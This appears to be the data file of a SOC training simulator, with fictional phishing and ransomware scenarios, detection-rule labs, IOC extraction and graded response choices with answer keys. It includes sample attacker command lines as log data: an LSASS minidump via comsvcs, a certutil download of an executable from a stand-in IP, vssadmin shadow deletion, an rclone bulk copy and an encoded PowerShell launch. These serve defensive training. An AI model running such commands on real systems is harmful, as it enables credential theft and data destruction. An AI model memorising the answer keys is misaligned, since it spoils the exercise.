/* © 2026 Ahmed Emad Eldeen Nasr — SOC Workbench data. All organisations, people, IPs and domains are fictional (RFC 5737 / .example). */
window.WB = {};
/* Tokens in {CURLY} are randomised per attempt (pools below), so every run has different values. */
WB.pools = {
  C2: ["198.51.100.61", "198.51.100.73", "203.0.113.45", "203.0.113.91", "192.0.2.144"],
  EXF: ["203.0.113.88", "198.51.100.120", "192.0.2.201", "203.0.113.17"],
  PHD: ["delta-frieght.example", "deltta-freight.example", "delta-freigth.example", "delta-freight-billing.example"],
  USER: ["r.samir", "m.hany", "s.adel", "n.fathy", "k.morsy"],
  WS: ["FIN-WS-17", "FIN-WS-21", "FIN-WS-08", "FIN-WS-33"],
  ADM: ["adm-ops1", "adm-ops2", "adm-infra"],
  RB: ["svc_report", "svc_bkp2", "sql_sync"]
};

WB.personas = {
  user: { name: "{USER}", role: "Finance user (affected)", av: "U" },
  it: { name: "Omar (IT Ops)", role: "Service desk lead", av: "IT" },
  mgr: { name: "Dina (SOC manager)", role: "Your manager", av: "M" },
  ciso: { name: "Hesham (CISO)", role: "Executive", av: "C" },
  legal: { name: "Mona (Legal / DPO)", role: "Legal & data protection", av: "L" },
  hr: { name: "Sara (HR)", role: "Human resources", av: "HR" },
  pr: { name: "Youssef (PR)", role: "Communications", av: "PR" }
};

WB.scenarios = [
{
  id: "S1", title: "Invoice Q4: from one click to the domain", level: "L2", mins: 180,
  brief: "Monday 08:55. A finance user reports a strange invoice email. You are the L2 on shift at Delta Freight. Alerts will keep arriving while you work — every query and message costs time on the clock.",
  sla: [["Triage first alert", 15], ["Contain patient zero", 45]],
  key: ["E1", "E2", "E3", "E4"],
  alerts: [
    { id: "A1", at: 0, sev: "MEDIUM", title: "User reported phishing: 'Invoice Q4'", src: "Report button", text: "{USER} reported an email from billing@{PHD} with Invoice_Q4.docm. Two colleagues got the same email." },
    { id: "A2", at: 8, sev: "HIGH", title: "Office spawned PowerShell (encoded)", src: "EDR", text: "WINWORD.EXE → powershell.exe -nop -w hidden -enc … on {WS} ({USER}). Network to {C2}:443." },
    { id: "A3", at: 30, sev: "MEDIUM", title: "Beacon score 0.91", src: "Analytics", text: "{WS} → cdn-sync-check.example every 300 s, 612 B." },
    { id: "A4", at: 55, sev: "HIGH", title: "Service binPath changed by non-admin", src: "Sysmon", text: "sc config AcmeSvc binPath= C:\\Users\\Public\\u.exe on {WS}.", unless: "iso_ws" },
    { id: "A5", at: 75, sev: "CRITICAL", title: "LSASS memory read", src: "Sysmon 10", text: "rundll32 comsvcs MiniDump of lsass.exe on {WS}. {ADM} has a disconnected RDP session there.", unless: "iso_ws" },
    { id: "A6", at: 120, sev: "CRITICAL", title: "Admin NTLM fan-out", src: "SIEM", text: "{ADM} NTLM type 3 logons to 6 servers from {WS} in 4 minutes.", unless: "iso_ws" },
    { id: "N1", at: 20, sev: "LOW", title: "Windows Update download spike", src: "Proxy", text: "120 hosts fetching from update.os-vendor.example.", noise: 1 },
    { id: "N2", at: 40, sev: "LOW", title: "Failed logon ×3 for h.ali", src: "AD", text: "Typo at 09:30, then success. h.ali on her own laptop.", noise: 1 }
  ],
  mail: {
    rows: [
      ["08:51", "billing@{PHD}", "{USER}@delta.example", "Invoice Q4 — action required", "Invoice_Q4.docm", "opened 09:02 · enabled content", "m1"],
      ["08:51", "billing@{PHD}", "m.hany@delta.example", "Invoice Q4 — action required", "Invoice_Q4.docm", "delivered · not opened", "m1"],
      ["08:51", "billing@{PHD}", "s.adel@delta.example", "Invoice Q4 — action required", "Invoice_Q4.docm", "opened 09:20 · protected view only", "m1"],
      ["08:40", "noreply@payroll.delta.example", "all-finance@delta.example", "Payslips available", "—", "delivered", "m2"]
    ],
    headers: { m1: [["From", "\"Delta Billing\" <billing@{PHD}>"], ["Return-Path", "<bounce@{PHD}>"], ["Received", "from mx.{PHD} ({C2})"], ["Authentication-Results", "spf=pass dkim=none dmarc=none header.from={PHD}"], ["Domain age", "3 days"], ["Message-ID", "<a81f@mx.{PHD}>"]],
               m2: [["From", "noreply@payroll.delta.example"], ["Authentication-Results", "spf=pass dkim=pass dmarc=pass"], ["Received", "from payroll.delta.example (10.40.1.25)"]] },
    ev: { m1: "E1" }
  },
  proxy: {
    note: "Proxy logs are written in local time (UTC+2). EDR and the SIEM use UTC — convert before you compare.",
    rows: [
      ["11:03", "{WS}", "{USER}", "GET http://{C2}/u.exe", "{C2}", "allowed", "214 KB", "E2"],
      ["11:05", "{WS}", "{USER}", "POST https://cdn-sync-check.example/c", "cdn-sync-check.example", "allowed", "612 B"],
      ["11:10", "{WS}", "{USER}", "POST https://cdn-sync-check.example/c", "cdn-sync-check.example", "allowed", "612 B"],
      ["11:12", "FIN-WS-05", "h.ali", "GET https://intranet.delta.example/", "intranet.delta.example", "allowed", "4 KB"],
      ["11:15", "{WS}", "{USER}", "POST https://cdn-sync-check.example/c", "cdn-sync-check.example", "allowed", "612 B"]
    ],
    dns: [["09:02:58", "{WS}", "cdn-sync-check.example", "{C2}"], ["09:03:01", "{WS}", "{C2} (no lookup — direct IP)", "—"], ["08:51:00", "mail-gw", "mx.{PHD}", "{C2}"], ["09:05:10", "FIN-WS-05", "intranet.delta.example", "10.40.1.20"]],
    late: { at: 35, rows: [["11:20", "{WS}", "{USER}", "POST https://cdn-sync-check.example/c", "cdn-sync-check.example", "allowed", "612 B"]], msg: "Proxy logs for 11:16–11:30 local arrived late (collector backlog)." }
  },
  pcap: {
    file: "{WS}_0900.pcapng",
    packets: [
      [1, "09:03:01.10", "10.40.3.17", "{C2}", "TCP", 74, "51544 → 80 [SYN]", 1],
      [2, "09:03:01.16", "{C2}", "10.40.3.17", "TCP", 74, "80 → 51544 [SYN, ACK]", 1],
      [3, "09:03:01.17", "10.40.3.17", "{C2}", "HTTP", 231, "GET /u.exe HTTP/1.1", 1],
      [4, "09:03:01.40", "{C2}", "10.40.3.17", "HTTP", 1514, "HTTP/1.1 200 OK (application/octet-stream)", 1],
      [5, "09:05:02.00", "10.40.3.17", "10.40.0.10", "DNS", 84, "Standard query A cdn-sync-check.example", 2],
      [6, "09:05:02.01", "10.40.0.10", "10.40.3.17", "DNS", 100, "Standard query response A {C2}", 2],
      [7, "09:05:02.20", "10.40.3.17", "{C2}", "TLS", 571, "Client Hello (SNI=cdn-sync-check.example)", 3],
      [8, "09:10:02.21", "10.40.3.17", "{C2}", "TLS", 571, "Client Hello (SNI=cdn-sync-check.example)", 4],
      [9, "09:04:00.00", "10.40.3.17", "10.40.1.20", "HTTP", 300, "GET / HTTP/1.1 (intranet)", 5]
    ],
    streams: {
      1: "GET /u.exe HTTP/1.1\nHost: {C2}\nUser-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0) WindowsPowerShell/5.1\n\nHTTP/1.1 200 OK\nContent-Type: application/octet-stream\nContent-Length: 219136\n\nMZ\u0090\u0000\u0003… (PE file)",
      2: "Query: cdn-sync-check.example A\nAnswer: {C2} TTL 60",
      3: "TLS 1.2 Client Hello\nSNI: cdn-sync-check.example\nJA3: 72a589da586844d7f0818ce684948eea",
      4: "TLS 1.2 Client Hello (repeat, +300 s)", 5: "GET / HTTP/1.1\nHost: intranet.delta.example\n\nHTTP/1.1 200 OK"
    },
    ev: { 3: "E2" }
  },
  sandbox: {
    "Invoice_Q4.docm": { wait: 12, verdict: "Malicious", score: 92, procs: ["WINWORD.EXE", "→ powershell.exe -nop -w hidden -enc …", "→ C:\\Users\\Public\\u.exe"], net: ["GET http://{C2}/u.exe", "TLS cdn-sync-check.example every 300 s"], files: ["C:\\Users\\Public\\u.exe (unsigned)"], sigs: ["Office spawns script interpreter", "Downloads executable", "Periodic beaconing"], ev: "E3" },
    "Payslip_Nov.pdf": { wait: 8, verdict: "No threats found", score: 3, procs: ["AcroRd32.exe"], net: [], files: [], sigs: [] }
  },
  cmdb: {
    "{WS}": { owner: "{USER}", dept: "Finance", role: "Workstation", crit: "Medium", os: "Windows 11 23H2", patch: "2026-11-12", loc: "Floor 3", note: "Admin {ADM} RDP'd last Thursday (helpdesk ticket INC-8812)." },
    "FS-FIN-01": { owner: "Finance IT", dept: "Finance", role: "File server (payroll, invoices)", crit: "High", os: "Windows Server 2019", patch: "2026-10-01", loc: "DC room A", note: "Payroll run every Monday 14:00 — downtime costs ≈ 8,000 USD/hour." },
    "DC-01": { owner: "Infra", dept: "IT", role: "Domain controller", crit: "Critical", os: "Windows Server 2022", patch: "2026-11-20", loc: "DC room A", note: "" }
  },
  vuln: {
    "{WS}": [["VULN-ACME-ACL", "AcmeSvc service ACL: Authenticated Users can change config (local privilege escalation)", "High", "Yes — used in privesc pattern"], ["CVE-EXAMPLE-2026-1101", "Office macro policy allows internet macros", "Medium", "Yes — initial execution"]],
    "FS-FIN-01": [["CVE-EXAMPLE-2026-0412", "SMBv1 enabled", "High", "Not in this attack (so far)"]]
  },
  iam: {
    "{USER}": { disp: "Finance analyst", groups: ["Finance-Users"], last: "09:01 from {WS}", mfa: "Push", status: "Enabled", sessions: ["{WS} (interactive)", "Outlook Web (09:15)"] },
    "{ADM}": { disp: "Ops admin", groups: ["Domain Admins", "Server-Admins"], last: "Thu 10:12 RDP to {WS}", mfa: "Push (VPN only)", status: "Enabled", sessions: ["{WS} (RDP, disconnected — not logged off)"], ev: "E4" }
  },
  itsm: {
    teams: { "IT Ops": ["Isolate {WS} from the network", "Reimage {WS}", "Block {C2} on the firewall", "Shut down FS-FIN-01"], "Mail team": ["Purge 'Invoice Q4' from all mailboxes", "Block sender domain {PHD}"], "AD team": ["Reset {USER} password + revoke sessions", "Log off {ADM} from {WS} and reset {ADM} twice"] },
    delay: 10
  },
  decisions: [
    { id: "iso_ws", label: "Isolate {WS} (EDR network isolation)", cost: 3, good: 1, by: 45, why: "Stops the attacker's foothold before privilege escalation." },
    { id: "purge", label: "Purge the email from all mailboxes", cost: 2, good: 1, why: "Removes the lure from the two other recipients." },
    { id: "block_c2", label: "Block {C2} and cdn-sync-check.example", cost: 2, good: 1, why: "Cuts C2 for any other infected host." },
    { id: "reset_adm", label: "Log off {ADM} everywhere and reset it twice", cost: 5, good: 1, why: "Its credentials were exposed in LSASS on {WS}." },
    { id: "iso_fs", label: "Isolate FS-FIN-01 now (business hours)", cost: 5, good: 0, impact: 16000, why: "No evidence yet that FS-FIN-01 is involved; isolating it stops payroll (≈8,000 USD/hour, ~2 h)." },
    { id: "wipe_now", label: "Reimage {WS} immediately", cost: 10, good: 0, why: "Destroys memory and disk evidence before collection; reimage only after triage collection." },
    { id: "collect", label: "Collect memory + triage package from {WS}", cost: 15, good: 1, why: "Preserves volatile evidence before eradication." }
  ],
  chat: [
    { p: "user", at: 3, q: "Hi, I opened the invoice and enabled editing because it said so… did I break something?", opts: [["Thanks for reporting so fast. Please leave the PC on, unplug the network cable, and don't log off — IT will bring a laptop.", 3, "Calm, specific instructions that preserve evidence."], ["You shouldn't have opened that. This is a serious violation.", 0, "Blaming discourages reporting next time."], ["Shut down the PC right now.", 1, "Shutting down destroys memory evidence."]] },
    { p: "mgr", at: 15, q: "Give me a one-line status. Do we need to wake anyone?", opts: [["Confirmed malicious macro on one finance workstation; C2 active; isolating and scoping now. Not yet escalated beyond L2.", 3, "Facts, actions, scope."], ["Not sure yet, still looking at logs.", 1, "Too vague for a manager."], ["We've been fully breached, call everyone.", 0, "Overstates; causes panic."]] },
    { p: "ciso", at: 80, q: "Do I need to brief the board today?", opts: [["Not yet: one host compromised and contained; admin credentials may be exposed — we're resetting them. I'll update at 12:00 with scope.", 3, "Plain language, impact, next update."], ["The JA3 matched and rundll32 hit lsass with 0x1410.", 0, "Jargon for an executive."], ["Yes, it's a disaster.", 0, "Unsupported."]] },
    { p: "legal", at: 100, q: "Is personal data involved? Do we have a notification clock running?", opts: [["No evidence of data access or exfiltration so far. We'll confirm by 14:00; if personal data was exposed, the 72-hour GDPR clock starts from when we became aware.", 3, "Accurate and conditional."], ["No, nothing to worry about.", 0, "Premature."], ["Yes, notify the regulator now.", 1, "Notification depends on facts and risk."]] }
  ],
  call: { who: "{USER}", text: "Me: Did you open Invoice_Q4 and click 'Enable Content'?\n{USER}: Yes, around 9:02. Excel— sorry, Word showed a yellow bar. Then nothing happened, so I reported it.\nMe: Did you type your password anywhere?\n{USER}: No.\nMe: Thanks — please leave the machine on and unplugged.", cost: 5 },
  questions: [
    ["Which external IP did the second stage come from?", "{C2}", "E2"],
    ["Which host is patient zero?", "{WS}", ""],
    ["Which privileged account must be reset?", "{ADM}", "E4"],
    ["Sender domain to block?", "{PHD}", "E1"]
  ],
  notify: { ask: "Is a regulator notification required right now?", opts: ["Yes — notify now", "Not yet — no evidence personal data was affected; reassess as scope grows", "Never — it's an IT issue"], ok: 1 },
  model: ["08:55 Triage A1: message trace + headers → look-alike domain, 1 opened with content.", "09:03 A2: sandbox the attachment; pcap shows GET /u.exe from {C2}.", "09:10 Purge mail; block {C2} + domain.", "09:15 Collect memory/triage, then isolate {WS} (before A4 at 09:50).", "09:20 CMDB/IAM: {ADM} RDP session on {WS} → reset twice, log off.", "Communicate: user (calm, evidence-preserving), manager (facts), CISO (plain), Legal (conditional, 72 h)."]
},
{
  id: "S2", title: "Friday 02:00: encrypted shares and a ransom note", level: "L3 / management", mins: 240,
  brief: "02:00 Friday. File servers show mass renames to .lockd and a ransom note. You lead the response. Several decisions are business decisions — you must advise and record them.",
  sla: [["Stop spread", 30], ["Executive briefing", 90]],
  key: ["E1", "E2", "E3"],
  alerts: [
    { id: "B1", at: 0, sev: "CRITICAL", title: "Mass file rename on FS-01", src: "EDR", text: "12,400 files renamed *.lockd in 6 minutes by svc_backup on FS-01; READ_ME_lockd.txt created." },
    { id: "B2", at: 10, sev: "CRITICAL", title: "Same pattern on FS-02", src: "EDR", text: "FS-02 starts renaming files.", unless: "iso_fs" },
    { id: "B3", at: 25, sev: "HIGH", title: "Large upload before encryption", src: "Cloud/CASB", text: "svc_backup uploaded 38 GB to files-share.example from FS-01 (00:40–01:50)." },
    { id: "B4", at: 40, sev: "HIGH", title: "WAF: SQL injection attempts on portal", src: "WAF", text: "1,900 blocked requests from 203.0.113.7 to portal.delta.example/login — unrelated to ransomware?", noise: 1 },
    { id: "B5", at: 60, sev: "HIGH", title: "Console logins to cloud backup account", src: "CloudTrail", text: "DeleteBackupVault attempted by api-backup key from {EXF}.", unless: "rotate_keys" }
  ],
  cloud: { rows: [["01:55", "api-backup (access key AKIA…EX1)", "ListBackupVaults", "{EXF}", "eu-west-1", "Success"], ["01:57", "api-backup", "DeleteRecoveryPoint", "{EXF}", "eu-west-1", "AccessDenied (vault lock)"], ["02:58", "api-backup", "DeleteBackupVault", "{EXF}", "eu-west-1", "AccessDenied"], ["Tue 10:00", "backup-svc role", "StartBackupJob", "10.40.0.50", "eu-west-1", "Success"]], ev: { 0: "E3" } },
  dlp: { rows: [["00:40", "CASB", "svc_backup", "Upload to files-share.example (unsanctioned)", "38 GB", "Allowed (no policy)", "E2"], ["01:10", "DLP", "FS-01", "Files with national ID numbers in transfer", "1,912 files", "Logged"], ["02:40", "WAF", "203.0.113.7", "SQLi on /login", "1,900 req", "Blocked"]] },
  cmdb: { "FS-01": { owner: "Infra", dept: "All", role: "File server (HR, contracts)", crit: "Critical", os: "Windows Server 2019", patch: "2026-09-10", loc: "DC room A", note: "Holds HR files with personal data." }, "FS-02": { owner: "Infra", dept: "Finance", role: "File server", crit: "High", os: "Windows Server 2019", patch: "2026-09-10", loc: "DC room A", note: "" } },
  iam: { "svc_backup": { disp: "Backup service", groups: ["Backup Operators", "Domain Admins (!)"], last: "02:00 FS-01", mfa: "n/a", status: "Enabled", sessions: ["FS-01", "FS-02"], ev: "E1" } },
  sandbox: { "lockd.exe": { wait: 15, verdict: "Ransomware", score: 99, procs: ["lockd.exe -path \\\\FS-01\\* -k <key>", "vssadmin delete shadows /all /quiet"], net: ["TLS to {EXF}:443 (key escrow)"], files: ["*.lockd", "READ_ME_lockd.txt"], sigs: ["Deletes shadow copies", "Mass encryption"] } },
  itsm: { teams: { "IT Ops": ["Isolate FS-01 and FS-02", "Disable svc_backup", "Restore from offline backup (test first)"], "Cloud team": ["Rotate api-backup access keys", "Confirm vault lock on backups"], "Legal": ["Engage outside counsel and insurer", "Place legal hold on logs and images"] }, delay: 15 },
  decisions: [
    { id: "iso_fs", label: "Isolate FS-01 and FS-02 now", cost: 5, good: 1, by: 10, why: "Stops further encryption; downtime is already happening." },
    { id: "dis_svc", label: "Disable svc_backup (domain-wide)", cost: 3, good: 1, why: "The account doing the encryption." },
    { id: "rotate_keys", label: "Rotate cloud backup access keys", cost: 5, good: 1, by: 60, why: "Protects the backups the attacker is trying to delete." },
    { id: "pay", label: "Recommend paying the ransom", cost: 5, good: 0, why: "No guarantee of decryption, may breach sanctions rules, funds crime; backups exist. A board/legal decision — your role is to advise with facts." },
    { id: "restore", label: "Recommend restore from locked backups after rebuild", cost: 5, good: 1, why: "Backups survived thanks to vault lock." },
    { id: "public", label: "Post a public statement immediately", cost: 2, good: 0, why: "Premature without facts; coordinate with Legal/PR first." },
    { id: "hold", label: "Legal hold + chain of custody on images", cost: 5, good: 1, why: "Evidence may be needed for insurer, regulator or court." }
  ],
  chat: [
    { p: "ciso", at: 20, q: "Board chair is asking: do we pay?", opts: [["My advice: not now. Backups survived in a locked vault; restore is feasible. Payment is a board + legal decision (sanctions, no guarantee). I'll bring the restore estimate by 06:00.", 3, "Facts, options, owner of the decision."], ["Yes, pay — it's faster.", 0, "Unsupported and not your decision alone."], ["We should never talk about it.", 0, "Avoids the question."]] },
    { p: "legal", at: 45, q: "HR files with ID numbers were on FS-01. What do you know?", opts: [["38 GB left FS-01 to an unsanctioned site before encryption; DLP logged 1,912 files with ID numbers. We became aware at 02:25 — treat that as the start of the 72-hour clock under GDPR Art. 33.", 3, "Facts + awareness time for the notification clock."], ["Nothing was taken, it's only encrypted.", 0, "Contradicts the CASB evidence."], ["Ask IT.", 0, "Unhelpful."]] },
    { p: "hr", at: 70, q: "Should we tell staff now? People will come in at 08:00.", opts: [["Yes, a short internal note before 08:00: systems down, don't turn on file shares, report anything odd; personal-data questions go to HR/Legal. Facts only, agreed with Legal/PR.", 3, "Timely, coordinated, factual."], ["No, keep it secret.", 0, "Staff will see outages; secrecy breeds rumours."], ["Tell them we were hacked by a nation state.", 0, "Speculation."]] },
    { p: "pr", at: 90, q: "A journalist emailed. What can I say?", opts: [["Holding statement: we're responding to an IT incident, services are partly unavailable, we're working with experts and will update customers directly. No attribution, no numbers yet.", 3, "Safe holding line."], ["Confirm 38 GB of HR data was stolen.", 0, "Unverified detail; Legal must approve."], ["No comment, and block the journalist.", 1, "Silence can hurt; a holding line is better."]] }
  ],
  call: { who: "Backup admin (on-call)", text: "Me: Are the cloud backups intact?\nAdmin: Vault lock is on with 30-day retention — deletes fail. Last good recovery point 23:00 Thursday.\nMe: Any change to svc_backup recently?\nAdmin: It was added to Domain Admins 'temporarily' in August for a migration.", cost: 5 },
  questions: [["Which account ran the encryption?", "svc_backup", "E1"], ["How much data left before encryption (GB)?", "38", "E2"], ["Which IP tried to delete the backups?", "{EXF}", "E3"]],
  notify: { ask: "Regulator notification under GDPR Art. 33?", opts: ["Yes — personal data likely exfiltrated: notify the supervisory authority without undue delay, within 72 hours of awareness where feasible (phased if needed)", "No — encryption is not a data breach", "Only if the attacker publishes the data"], ok: 0 },
  model: ["02:00 Confirm pattern; isolate FS-01/FS-02 within 10 min; disable svc_backup.", "02:25 CASB/DLP: 38 GB upload with ID-number files → personal-data breach likely; tell Legal the awareness time.", "02:30 Rotate backup keys before B5 (attacker tries to delete vault).", "Legal hold + chain of custody on images.", "Advise: no payment, restore from locked backups after rebuild; board decides with Legal.", "Comms: CISO (options), Legal (facts, 72 h), HR (staff note), PR (holding statement)."]
}];

/* ---------- Alert fatigue queue (generated) ---------- */
WB.fatigue = {
  real: [
    { t: "10:14", rule: "New service with encoded PowerShell", host: "SRV-APP-07", user: "SYSTEM", detail: "7045 WinDefendUpd → cmd /c powershell -nop -enc …", why: "Service ImagePath is an encoded command." },
    { t: "11:02", rule: "Logon from new country", host: "VPN", user: "m.hany", detail: "Success from 203.0.113.140 (new country) 20 min after a logon from Cairo; MFA push approved", why: "Impossible travel + approved push = MFA fatigue or token theft." },
    { t: "12:47", rule: "Rare process: rclone.exe", host: "FS-FIN-01", user: "svc_report", detail: "rclone copy D:\\Finance remote:bkp --transfers 16", why: "Bulk copy tool on a file server by a service account." }
  ],
  noiseRules: [["Failed logon (single)", "user typo then success"], ["AV: PUP adware blocked", "browser toolbar blocked and removed"], ["Windows Update download", "update.os-vendor.example"], ["DNS query to ad network", "ads.example blocked"], ["USB device connected", "approved company USB"], ["Scheduled task created", "GoogleUpdateTaskMachine"], ["PowerShell started", "SCCM client health script (signed)"], ["Port scan detected", "vuln scanner 10.40.9.50 (approved window)"], ["Certificate expiring", "intranet cert 20 days"], ["Large email attachment", "marketing brochure 18 MB"]],
  hosts: ["FIN-WS-05", "HR-WS-02", "OPS-WS-11", "MKT-WS-04", "ENG-WS-19", "SRV-APP-02", "LAB-WS-01"],
  users: ["h.ali", "a.mansour", "t.saad", "o.kamal", "l.nour", "z.labib"],
  note: "Heads-up: the EDR console shows UTC; the VPN appliance logs in local time (UTC+2). One source (DNS) is 20 minutes behind today."
};

/* ---------- Detection engineering lab ---------- */
WB.det = {
  events: [
    { id: 1, EventID: 1, Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", CommandLine: "powershell -nop -w hidden -enc SQBFAFgA", User: "DELTA\\r.samir", mal: 1 },
    { id: 2, EventID: 1, Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ParentImage: "C:\\Windows\\CCM\\CcmExec.exe", CommandLine: "powershell -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\health.ps1", User: "NT AUTHORITY\\SYSTEM", mal: 0 },
    { id: 3, EventID: 1, Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ParentImage: "C:\\Windows\\explorer.exe", CommandLine: "powershell -EncodedCommand JABjAD0A", User: "DELTA\\m.hany", mal: 1 },
    { id: 4, EventID: 1, Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", ParentImage: "C:\\Program Files\\Acme\\AcmeAgent.exe", CommandLine: "powershell -enc ZwBlAHQALQBzAGUAcgB2AGkAYwBlAA== # Acme approved inventory", User: "NT AUTHORITY\\SYSTEM", mal: 0 },
    { id: 5, EventID: 1, Image: "C:\\Windows\\System32\\rundll32.exe", ParentImage: "C:\\Users\\Public\\u.exe", CommandLine: "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\l.dmp full", User: "NT AUTHORITY\\SYSTEM", mal: 1 },
    { id: 6, EventID: 10, SourceImage: "C:\\Windows\\System32\\rundll32.exe", TargetImage: "C:\\Windows\\System32\\lsass.exe", GrantedAccess: "0x1410", mal: 1 },
    { id: 7, EventID: 10, SourceImage: "C:\\Program Files\\Windows Defender\\MsMpEng.exe", TargetImage: "C:\\Windows\\System32\\lsass.exe", GrantedAccess: "0x1000", mal: 0 },
    { id: 8, EventID: 7045, ServiceName: "WinDefendUpd", ImagePath: "cmd /c powershell -nop -enc SQBFAFgA", mal: 1 },
    { id: 9, EventID: 7045, ServiceName: "Splunkd", ImagePath: "C:\\Program Files\\Splunk\\bin\\splunkd.exe", mal: 0 },
    { id: 10, EventID: 7045, ServiceName: "BTOBTO", ImagePath: "%SystemRoot%\\aKbQ.exe", mal: 1 },
    { id: 11, EventID: 1, Image: "C:\\Windows\\System32\\sc.exe", ParentImage: "C:\\Windows\\System32\\cmd.exe", CommandLine: "sc config AcmeSvc binPath= C:\\Users\\Public\\u.exe", User: "DELTA\\r.samir", mal: 1 },
    { id: 12, EventID: 1, Image: "C:\\Windows\\System32\\sc.exe", ParentImage: "C:\\Windows\\System32\\cmd.exe", CommandLine: "sc query wuauserv", User: "DELTA\\h.ali", mal: 0 },
    { id: 13, EventID: 1, Image: "C:\\Windows\\System32\\certutil.exe", ParentImage: "C:\\Windows\\System32\\cmd.exe", CommandLine: "certutil -urlcache -split -f http://203.0.113.94/t.txt C:\\Users\\Public\\t.exe", User: "DELTA\\l.hassan", mal: 1 },
    { id: 14, EventID: 1, Image: "C:\\Windows\\System32\\certutil.exe", ParentImage: "C:\\Windows\\System32\\cmd.exe", CommandLine: "certutil -verify C:\\certs\\intranet.cer", User: "DELTA\\it.admin", mal: 0 },
    { id: 15, EventID: 1, Image: "C:\\Windows\\System32\\cmd.exe", ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", CommandLine: "cmd /c whoami & net group \"domain admins\" /domain", User: "DELTA\\s.adel", mal: 1 }
  ],
  tasks: [
    { t: "Detect Office applications spawning PowerShell or cmd.", start: "title: Office child shell\ndetection:\n  sel:\n    EventID: 1\n    ParentImage|endswith:\n      - '\\WINWORD.EXE'\n    Image|endswith: '\\powershell.exe'\n  condition: sel", target: [1, 15] },
    { t: "Detect encoded PowerShell — then tune out the approved Acme inventory script without losing coverage.", start: "title: Encoded PowerShell\ndetection:\n  sel:\n    EventID: 1\n    CommandLine|contains:\n      - ' -enc '\n  condition: sel", target: [1, 3] },
    { t: "Detect LSASS access that is not from Defender (Sysmon 10).", start: "title: LSASS access\ndetection:\n  sel:\n    EventID: 10\n    TargetImage|endswith: '\\lsass.exe'\n  condition: sel", target: [6] },
    { t: "Detect suspicious services (7045): commands or random binaries in System32 — but not Splunkd.", start: "title: Suspicious service\ndetection:\n  sel:\n    EventID: 7045\n  condition: sel", target: [8, 10] },
    { t: "Detect certutil used as a downloader (not for certificate checks).", start: "title: Certutil download\ndetection:\n  sel:\n    Image|endswith: '\\certutil.exe'\n  condition: sel", target: [13] }
  ]
};

/* ---------- YARA lab ---------- */
WB.yara = {
  files: [
    { name: "u.exe", mal: 1, data: "MZ\u0090 This program cannot be run in DOS mode. cdn-sync-check.example /c POST Mozilla/5.0 Global\\dfr-mtx-7781 kernel32.dll wininet.dll", wide: "cdn-sync-check.example" },
    { name: "u_v2.exe", mal: 1, data: "MZ\u0090 This program cannot be run in DOS mode. cdn-sync-check.example /c2 POST Global\\dfr-mtx-7781 wininet.dll advapi32.dll" },
    { name: "u_v3.exe", mal: 1, data: "MZ\u0090 This program cannot be run in DOS mode. sync-check-cdn.example /api POST Global\\dfr-mtx-7781 wininet.dll" },
    { name: "notepad.exe", mal: 0, data: "MZ\u0090 This program cannot be run in DOS mode. Notepad kernel32.dll user32.dll comdlg32.dll" },
    { name: "updater.exe", mal: 0, data: "MZ\u0090 This program cannot be run in DOS mode. update.os-vendor.example POST wininet.dll Global\\OSUpdateMutex" },
    { name: "report.txt", mal: 0, data: "Notes: the beacon went to cdn-sync-check.example every 300 s. Mutex Global\\dfr-mtx-7781 seen in memory." }
  ],
  start: "rule Delta_Beacon\n{\n  strings:\n    $a = \"cdn-sync-check.example\"\n  condition:\n    $a\n}",
  task: "Write a rule that matches all three dropper variants (u.exe, u_v2.exe, u_v3.exe) and none of the clean files — note that report.txt mentions the same strings but is not a PE file."
};

/* ---------- Suricata lab ---------- */
WB.suri = {
  events: [
    { id: 1, proto: "http", "http.host": "203.0.113.94", "http.uri": "/t.txt", "http.user_agent": "Microsoft-CryptoAPI/10.0", mal: 1 },
    { id: 2, proto: "http", "http.host": "update.os-vendor.example", "http.uri": "/msdownload/kb.cab", "http.user_agent": "Microsoft-CryptoAPI/10.0", mal: 0 },
    { id: 3, proto: "http", "http.host": "198.51.100.61", "http.uri": "/u.exe", "http.user_agent": "Mozilla/5.0 WindowsPowerShell/5.1", mal: 1 },
    { id: 4, proto: "http", "http.host": "intranet.delta.example", "http.uri": "/scripts/inv.ps1", "http.user_agent": "Mozilla/5.0 WindowsPowerShell/5.1", mal: 0 },
    { id: 5, proto: "dns", "dns.query": "aGVsbG8gd29ybGQgdGhpcyBpcyBkYXRh.t.data-sync.example", mal: 1 },
    { id: 6, proto: "dns", "dns.query": "www.delta.example", mal: 0 }
  ],
  start: "alert http any any -> any any (msg:\"PowerShell download\"; http.user_agent; content:\"PowerShell\"; sid:1000001;)",
  task: "Write up to three rules (one per line) that alert on events 1, 3 and 5 only. Supported: http.host / http.uri / http.user_agent / dns.query sticky buffers, content:\"…\", nocase, and !content (negation)."
};

/* ---------- IOC extraction ---------- */
WB.ioc = {
  report: "TLP:AMBER — Delta Freight incident summary (draft)\nOn Monday at 08:51 UTC three users received 'Invoice Q4' from billing@delta-frieght[.]example. The document (SHA-256 3f9a1c0e6b2d4f8a9c7e5d1b0a2c4e6f8a1b3c5d7e9f0a2b4c6d8e0f1a3b5c7d) launched PowerShell that fetched hxxp://198.51.100.61/u.exe. The implant beaconed to cdn-sync-check[.]example every 300 seconds. Later the attacker used the internal host 10.40.3.17 to move to servers, and uploaded data to 203.0.113.88 over HTTPS. Note: update.os-vendor.example traffic was normal and unrelated. The internal file server FS-FIN-01 is a victim, not an indicator.",
  answer: ["delta-frieght.example", "3f9a1c0e6b2d4f8a9c7e5d1b0a2c4e6f8a1b3c5d7e9f0a2b4c6d8e0f1a3b5c7d", "198.51.100.61", "http://198.51.100.61/u.exe", "cdn-sync-check.example", "203.0.113.88"],
  notIoc: ["10.40.3.17", "update.os-vendor.example", "fs-fin-01"]
};

/* ---------- Static malware triage (CTF flags) ---------- */
WB.triage = {
  name: "u.exe (simulated sample)",
